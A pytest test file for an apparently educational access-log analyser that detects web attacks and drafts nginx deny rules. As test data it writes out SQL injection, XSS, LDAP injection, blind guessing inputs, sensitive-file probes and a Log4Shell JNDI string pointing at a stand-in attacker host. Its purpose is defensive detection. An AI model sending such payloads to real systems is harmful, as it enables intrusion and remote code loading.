import gzip
import io
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import log_check
from lab.log_check import analyze_log, as_text, sample_log


def row(target="/", status=200, ip="203.0.113.7", second=0, method="GET", agent="Firefox"):
    stamp = time.strftime("%d/Mar/2026:%H:%M:%S +0900", time.gmtime(second))
    return f'{ip} - - [{stamp}] "{method} {target} HTTP/1.1" {status} 10 "-" "{agent}"'


def report(*rows):
    return analyze_log("\n".join(rows))


def titles(*rows):
    return {f.title: f for f in report(*rows).findings}


def test_sample_tells_the_whole_story():
    found = {f.title: f for f in analyze_log(sample_log()).findings}
    assert found["숨겨야 할 파일이 열림"].where == "/.env"
    brute = found["비밀번호 대입 공격"]
    assert brute.verdict == "통했을 가능성 큼" and "302" in brute.evidence[0]
    assert "500번대" in found["SQL 인젝션 시도"].why
    assert found["XSS 시도"].actor == "203.0.113.50"  # 두 번 인코딩한 값
    assert found["경로 조작 시도"].verdict == "막힌 것으로 보임"
    assert {"숨은 페이지 찾기", "번호를 바꿔 가며 자료를 훑음", "공격 도구 사용", "비밀 값이 주소에 담겨 기록에 남음"} <= set(found)


def test_ordinary_visits_are_quiet():
    rows = [row(p, ip=f"198.51.100.{n % 5}", second=n * 3) for n, p in enumerate(
        ["/", "/a.css", "/search?q=C%2B%2B+book", "/products?page=3", "/orders/1001", "/favicon.ico", "/login"] * 30)]
    rows += [row("/login", 302, second=700 + n * 40, method="POST") for n in range(12)]
    rows += [row(f"/list?page={n}", second=2000 + n) for n in range(40)]
    assert report(*rows).findings == []


def test_formats():
    lines = ['127.0.0.1 - - [26/Dec/2026 00:40:04] "GET /a HTTP/1.1" 200 -',  # 이 실습 사이트가 남기는 모양
             '2001:db8::1 - bob [26/Dec/2026:00:40:05 +0900] "GET /b HTTP/2.0" 200 5 "-" "say \\"hi\\""',
             'my.site:443 203.0.113.9 - - [26/Dec/2026:00:40:06 +0900] "GET /c HTTP/1.1" 200 5']
    r = report(*lines, "쓰레기", '999.1.1.1 - - [26/Dec/2026:00:40:06 +0900] "GET / HTTP/1.1" 200 5',
               '1.1.1.1 - - [99/Dec/2026:00:40:06 +0900] "GET / HTTP/1.1" 200 5')
    assert (r.total, r.skipped) == (3, 3)
    assert {c[0] for c in r.clients} == {"127.0.0.1", "2001:db8::1", "203.0.113.9"}
    for text in ("", "\n\n", "hello"):
        with pytest.raises(ValueError):
            analyze_log(text)


@pytest.mark.parametrize("text,url", [
    (row("/x?q=\\x22<script>"), "/x?q=\"<script>"),  # nginx
    (row('/x?q=\\"<script>'), '/x?q="<script>'),  # Apache
    ("shop.test:443 " + row("/%EA%B0%80?q=1"), "/가?q=1"),
    ('INFO:werkzeug:127.0.0.1 - - [25/Dec/2026 16:03:35] "\x1b[33mGET /x?q="a\' OR 1=1 -- HTTP/1.1\x1b[0m" 404 -', "/x?q=\"a' OR 1=1 --"),
])
def test_how_servers_write_quotes(text, url):
    found = report(text.replace("\\", "\\"), row("/a?q=1' OR '1'='1"))
    assert found.total == 2
    entry = log_check.to_entry(1, log_check.Reader().read(text.replace("\\", "\\")))
    assert entry.url == url


def test_iis():
    found = report("#Software: Microsoft Internet Information Services 10.0",
                   "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) sc-status",
                   "2026-12-25 07:00:00 10.0.0.1 GET /a.aspx id=1'+OR+1=1-- 80 203.0.113.9 sqlmap/1.8+(x) 500",
                   "2026-12-25 07:00:01 10.0.0.1 GET / - 80 203.0.113.9 - 200", "2026-12-25 07:00:01 x")
    assert (found.total, found.skipped) == (2, 1)
    assert {"SQL 인젝션 시도", "공격 도구 사용"} <= {f.title for f in found.findings}


def test_packet_page_points_here(client):  # noqa: F811
    assert "접속 기록 분석" in send(client, file=(io.BytesIO(row().encode()), "a.log")).text


def test_bruteforce_kinds():
    tries = [row("/login", 401, second=n, method="POST") for n in range(12)]
    assert titles(*tries)["비밀번호 대입 공격"].verdict == "응답만으로는 알 수 없음"
    assert titles(*tries, row("/login", 429, second=13, method="POST"))["비밀번호 대입 공격"].verdict == "막힌 것으로 보임"
    spread = [row("/login", 401, ip=f"203.0.113.{n % 10}", second=n, method="POST") for n in range(40)]
    assert set(titles(*spread)) == {"여러 주소로 나눈 비밀번호 대입 의심"}


def test_exposed_files_and_shell():
    found = titles(row("/.git/config"), row("/uploads/a/cat.php", method="POST", second=1), row("/db.sql.gz", 404, second=2))
    assert set(found) == {"숨겨야 할 파일이 열림", "올린 파일 폴더에서 스크립트가 실행됨", "숨은 파일을 찾아봄"}
    assert not titles(row("/uploads/cat.png"), row("/docs/environment"), row("/.well-known/security.txt"))


def test_log4shell_flood_and_secret():
    assert "Log4Shell 시도" in titles(row(agent="${jndi:ldap://evil.example/a}"))
    assert "요청을 한꺼번에 퍼부음" in titles(*[row(second=n // 60) for n in range(400)])
    r = report(row("/reset?token=supersecretvalue"))
    assert "supersecretvalue" not in as_text(r) and r.findings


def test_block_rules_skip_myself():
    attack = "/a?q=%3Cscript%3E"
    assert report(row(attack, ip="127.0.0.1")).rules == []
    rules = dict(report(row(attack)).rules)
    assert rules["nginx (server 블록 안)"] == "deny 203.0.113.7;"


def test_large_log_is_fast_enough():
    text = "\n".join(row(f"/p/{n}?a={n}&b=hello+world", ip=f"10.0.{n % 200}.{n % 250}", second=n // 50) for n in range(20_000))
    began = time.perf_counter()
    assert analyze_log(text).total == 20_000
    assert time.perf_counter() - began < 15


def test_page(client):  # noqa: F811
    page = send(client, "/logs/file", sample="1").text
    assert "비밀번호 대입 공격" in page and "deny 203.0.113.7;" in page
    packed = gzip.compress(sample_log().encode())
    assert "숨겨야 할 파일이 열림" in send(client, "/logs/file", file=(io.BytesIO(packed), "access.log.gz")).text
    page = send(client, "/logs/file", text=row("/a?q=%3Cscript%3Ealert(1)%3C/script%3E")).text
    assert "XSS 시도" in page and "<script>alert" not in page
    assert "읽을 수 있는 줄이 없습니다" in send(client, "/logs/file", text="hello").text
    assert "압축을 풀지 못했습니다" in send(client, "/logs/file", file=(io.BytesIO(b"\x1f\x8bxx"), "a.gz")).text
    assert "고르거나" in send(client, "/logs/file").text
    assert "[높음]" in send(client, "/logs/file", sample="1", format="txt").text
    assert analyze_log(client.get("/logs/sample-access.log").text).total > 100


def test_command_line(tmp_path, capsys):
    path = tmp_path / "access.log"
    path.write_text(sample_log(), "utf-8")
    assert log_check.main([str(path)]) == 0 and "비밀번호 대입 공격" in capsys.readouterr().out
    assert log_check.main([str(path), "--out", str(tmp_path / "r.txt")]) == 0
    assert log_check.main([str(tmp_path / "none")]) == 1


S3 = ('79a59df900b949e5 my-bucket [06/Feb/2019:00:00:{:02} +0000] {} {} 3E57427F3EXAMPLE {} a/b.zip '
      '"{} HTTP/1.1" {} - 113 - 7 - "-" "S3Console/0.4" - s9lzHYrFp76ZVxRcpX9+5cjAnEH2ROuNkd2BHfIa6UkFVdtjf5mKR3/eTPFvsiP/XV/VLi31234= SigV4 ECDHE-RSA-AES128-GCM-SHA256 AuthHeader')
IAM = "arn:aws:iam::123456789012:user/uploader"


def test_amazon_formats():
    cloudfront = ("#Version: 1.0\n#Fields: date time x-edge-location sc-bytes c-ip cs-method cs(Host) cs-uri-stem sc-status cs(Referer) cs(User-Agent) cs-uri-query\n"
                  "2019-12-04\t21:02:31\tLAX1\t392\t192.0.2.100\tGET\td111111abcdef8.cloudfront.net\t/index.html\t200\t-\tsqlmap/1.8%20(x)\tid=1%20UNION%20SELECT%201\n"
                  "2019-12-04\t21:02:32\tLAX1\t392\t2001:db8::7\tGET\td111111abcdef8.cloudfront.net\t/\t200\t-\t-\t-")
    found = report(cloudfront)
    assert (found.total, found.skipped) == (2, 0) and {"SQL 인젝션 시도", "공격 도구 사용"} <= {f.title for f in found.findings}
    balancer = ('https 2018-07-02T22:23:00.186641Z app/my-loadbalancer/50dc6c495c0c9188 {} 10.0.0.1:80 0.086 0.048 0.037 {} 200 0 57 '
                '"GET https://www.example.com:443/.env HTTP/1.1" "curl/7.46.0" ECDHE-RSA-AES128-GCM-SHA256 TLSv1.2 arn:aws:x')
    found = report(balancer.format("192.168.131.39:2817", 200), balancer.format("[2001:db8::7]:443", 460), balancer.format("192.0.2.1:1", "-"))
    assert found.total == 3 and {c[0] for c in found.clients} == {"192.168.131.39", "2001:db8::7", "192.0.2.1"}
    assert [f.title for f in found.findings][0] == "숨겨야 할 파일이 열림"


def test_storage_strangers():
    found = report(S3.format(1, "203.0.113.9", "-", "REST.GET.BUCKET", "GET /my-bucket?list-type=2", 200),
                   S3.format(2, "203.0.113.9", "-", "REST.PUT.OBJECT", "PUT /my-bucket/app.js", 200),
                   S3.format(3, "203.0.113.9", "-", "REST.GET.BUCKET", "GET /my-bucket?acl", 403),
                   '79a59df900b949e5 my-bucket [06/Feb/2019:00:00:38 +0000] - AmazonS3 3E57 S3.EXPIRE.OBJECT a.log "-" - - - 10 - - "-" "-" -')
    assert {f.title for f in found.findings} == {"로그인 없이 저장소의 파일 목록을 봄", "로그인 없이 저장소의 파일을 바꿈"}
    assert (found.total, found.skipped, found.rules) == (3, 0, []) and all(f.verdict == log_check.VERDICTS[0] for f in found.findings)


def test_storage_keys():
    def calls(who, *more, url="GET /my-bucket/backup.zip"):
        return report(*[S3.format(n, "192.0.2.40", who, "REST.PUT.OBJECT", "PUT /my-bucket/a.jpg", 200) for n in range(3)],
                      *[S3.format(10 + n, ip, who, "REST.GET.OBJECT", url, 200) for n, ip in enumerate(more)]).findings
    odd, = calls(IAM, "203.0.113.9", "192.0.2.40", "203.0.113.9")
    assert odd.actor == "203.0.113.9" and len(odd.frames) == 2 and "192.0.2.40" in odd.why and "(계정 uploader)" in odd.evidence[0]
    assert calls(IAM, "192.0.2.40") == [] == calls("arn:aws:sts::123456789012:assumed-role/web/i-0a", "203.0.113.9")
    signed = "GET /my-bucket/a.pdf?X-Amz-Credential=x&X-Amz-Signature=0123456789abcdef0123456789abcdef"
    assert calls(IAM, "203.0.113.9", url=signed) == []
    entry = report(S3.format(1, "192.0.2.1", IAM, "REST.GET.OBJECT", signed, 200)).entries[0]
    assert "0123456789abcdef" not in entry.url


def _asked(values, statuses):
    from urllib.parse import quote
    return "".join(f'203.0.113.9 - - [08/Jun/2027:21:0{n // 60}:{n % 60:02} +0900] "GET /find?id={quote(value)} HTTP/1.1" {status} 90 "-" "x"\n'
                   for n, (value, status) in enumerate(zip(values, statuses)))


def test_guessing_one_letter_at_a_time():
    ldap = analyze_log(_asked([f"kim)(phone=01{n % 10}*" for n in range(12)], [404] * 11 + [200]))
    titles = {f.title: f for f in ldap.findings}
    assert "LDAP 인젝션 시도" in titles
    assert "12번" in titles["있음과 없음만 보고 한 글자씩 알아냄"].why and "3글자" in titles["있음과 없음만 보고 한 글자씩 알아냄"].why
    sql = analyze_log(_asked([f"1' AND substr(pw,1,1)='{n}" for n in range(12)], [200] * 12))
    assert "SQL로 한 글자씩 물어봄" in {f.title for f in sql.findings}


def test_ordinary_searches_are_not_guessing():
    words = ["김(영업)", "length (cm)", "a*b", "(주)가게", "f(x)=2*x"] * 5
    few = analyze_log(_asked(words, [200, 404] * 13))
    assert not {f.title for f in few.findings} & {"LDAP 인젝션 시도", "SQL로 한 글자씩 물어봄", "있음과 없음만 보고 한 글자씩 알아냄"}


def test_visitor_pretending_to_be_the_payment_company():
    company = [row("/webhooks/payment", 204, "198.51.100.50", n * 60, "POST", "Pay/2") for n in range(5)]
    visitor = [row(p, 200, "203.0.113.9", 400 + n) for n, p in enumerate(("/", "/orders"))]
    assert not [f for f in report(*company, *visitor).findings if "알림" in f.title]
    fake = [row("/webhooks/payment", s, "203.0.113.9", 500 + n, "POST") for n, s in enumerate((400, 204))]
    found, = [f for f in report(*company, *visitor, *fake).findings if "알림" in f.title]
    assert found.severity == "높음" and found.actor == "203.0.113.9" and "2번 불렀습니다. 1번은" in found.why
    assert "방문자가 알림을 받는 주소를 두드림" in titles(*company, *visitor, fake[0])
